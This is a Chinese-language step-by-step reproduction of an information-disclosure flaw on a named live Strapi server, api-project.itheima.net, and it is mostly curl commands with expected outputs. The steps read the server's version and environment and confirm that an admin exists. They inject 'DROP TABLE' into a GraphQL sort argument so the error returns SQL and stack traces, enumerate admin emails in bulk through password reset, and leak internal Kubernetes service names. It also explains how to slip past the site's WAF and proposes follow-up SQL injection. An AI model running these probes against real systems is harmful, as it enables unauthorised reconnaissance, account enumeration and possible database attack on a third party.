# api-project.itheima.net Strapi 开发模式信息泄露

## 前置条件
- 目标：https://api-project.itheima.net（边缘 223.5.179.239，阿里云 yundun WAF + Tengine）
- 全程零账号 / 零 Token / 零 Cookie
- 本地有 HTTP 代理时须 `curl --noproxy '*'` 直连（mitmproxy/Python urllib 会被 WAF 按 TLS 指纹拦 405 / SSL EOF）
- 指纹：Strapi 3.0.0-beta.18.7，development，autoReload=true，后端 SQLite

## 复现步骤与判据

### 1) 版本/环境直读
```
curl --noproxy '*' -sS 'https://api-project.itheima.net/admin/init'
```
判据：HTTP 200，body 含 `"currentEnvironment":"development"`、`"strapiVersion":"3.0.0-beta.18.7"`、`"autoReload":true`、`"uuid":"e92c..."`

### 2) 管理员存在性
```
curl --noproxy '*' -sS 'https://api-project.itheima.net/users-permissions/init'
```
判据：HTTP 200 `{"hasAdmin":true}`

### 3) GraphQL sort 错误回显完整 SQL 与源码路径
```
curl --noproxy '*' -sS -X POST 'https://api-project.itheima.net/graphql' \
  -H 'Content-Type: application/json' \
  --data '{"query":"{ pContents(sort: \"name; DROP TABLE\") { id name } }"}'
```
判据：HTTP 200，errors[0].message 回显 `select \`p_contents\`.* from \`p_contents\` order by \`name; DROP TABLE\` asc limit 100 - SQLITE_ERROR: no such column: name; DROP TABLE`；extensions.exception.stacktrace 含 `/srv/app/node_modules/...`（后端 SQLite，sort 值直接拼进 ORDER BY 反引号内）

### 4) admin 忘记密码邮箱枚举
```
curl --noproxy '*' -sS -X POST 'https://api-project.itheima.net/admin/auth/forgot-password' \
  -H 'Content-Type: application/json' \
  --data '{"email":"admin@itcast.cn","url":"https://example.com/reset"}'
```
判据：邮箱不存在 → HTTP 400 `"This email does not exit"`；存在 → 返回不同文案，据此批量枚举管理员邮箱

### 5) 内网 K8s 服务名泄露
POST /api multipart 上传 mutation 报错 → HTTP 500 回显 `POST http://pip-strapi.itcast-pip.svc.cluster.local:1337/graphql 500` 与堆栈，泄露内网服务名与 GraphQL 反代链路

## 失败常见原因
- 自动化代理/urllib 直连被 WAF 拦（405 / SSL EOF）→ 改 `curl --noproxy '*'`
- /admin/init 404 → 非 Strapi 或路由被改，先 GET /admin 确认框架
- GraphQL 无响应 → 确认 `Content-Type: application/json` 且 query 为合法单行 JSON

## 后续可测方向（未在本条验证）
sort 值被拼进 `ORDER BY \`<value>\`` 反引号内；若 sort 值含反引号能否闭合形成注入（堆叠/布尔/时间盲注）需另行实测，本条仅定位为信息泄露。